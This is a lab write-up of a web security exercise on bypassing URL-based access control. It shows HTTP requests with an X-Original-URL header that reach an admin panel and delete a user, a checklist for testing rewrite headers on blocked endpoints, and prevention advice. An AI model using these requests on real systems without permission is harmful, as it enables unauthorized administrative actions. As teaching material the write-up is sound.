## Lab Overview

**Vulnerability:** URL-based Access Control Can Be Circumvented

**Category:** Vertical Privilege Escalation / Broken Access Control

---

# Goal

Bypass the URL-based access control mechanism to access the administrator functionality and delete the user **Carlos**.

---

# Recon

While testing the application, the administrator panel was discovered:

```http
GET /admin
```

The response returned:

```text
Access Denied
```

This indicated that the endpoint existed but access was restricted.

---

# Discovery

Tested the non-standard HTTP header:

```http
X-Original-URL
```

`X-Original-URL` tells the backend server to process the request as if it were originally made to another URL.

The following request was sent:

```http
GET / HTTP/2
X-Original-URL: /admin
```

The server returned:

```http
200 OK
```

The administrator page became accessible and exposed privileged actions.

Example:

```html
<a href="/admin/delete?username=wiener">Delete</a>

<a href="/admin/delete?username=carlos">Delete</a>
```

---

# Exploitation

The delete functionality was tested.

First attempt:

```http
GET / HTTP/2
X-Original-URL: /admin/delete?username=carlos
```

Response:

```http
400 Bad Request

"Missing parameter 'username'"
```

The application ignored the query string inside the header.

The request was modified:

```http
GET /?username=carlos HTTP/2
X-Original-URL: /admin/delete
```

The backend interpreted the request as:

```text
/admin/delete?username=carlos
```

Carlos was successfully deleted.

---

# Root Cause

The application relied on URL-based filtering performed by the front-end server.

However, the backend trusted the value supplied in the `X-Original-URL` header and processed that path instead.

Because authorization was enforced only on the visible URL, an attacker could bypass the restriction by rewriting the requested path.

---

# Testing Methodology

When an endpoint returns **403 Forbidden** or **Access Denied**:

1. Test the `X-Original-URL` header.
    
2. Test the `X-Rewrite-URL` header.
    
3. Compare responses with and without the header.
    
4. If query parameters inside the header are ignored, move them to the request URL.
    

---

# Impact

An attacker may be able to:

- Access hidden administrator endpoints.
    
- Perform privileged administrative actions.
    
- Delete users.
    
- Completely bypass URL-based access restrictions.
    

---

# Prevention

- Ignore client-controlled rewrite headers unless absolutely necessary.
    
- Perform authorization checks after URL rewriting.
    
- Apply access control on the backend instead of relying on front-end URL filtering.
    

---

# Key Takeaways

- `X-Original-URL` can bypass URL-based access control on misconfigured applications.
    
- Always test rewrite headers when an endpoint is blocked with **403** or **Access Denied**.
    
- Backend authorization must not rely on the original request path alone.
    
- If query parameters are ignored inside the header, place them in the actual request URL instead.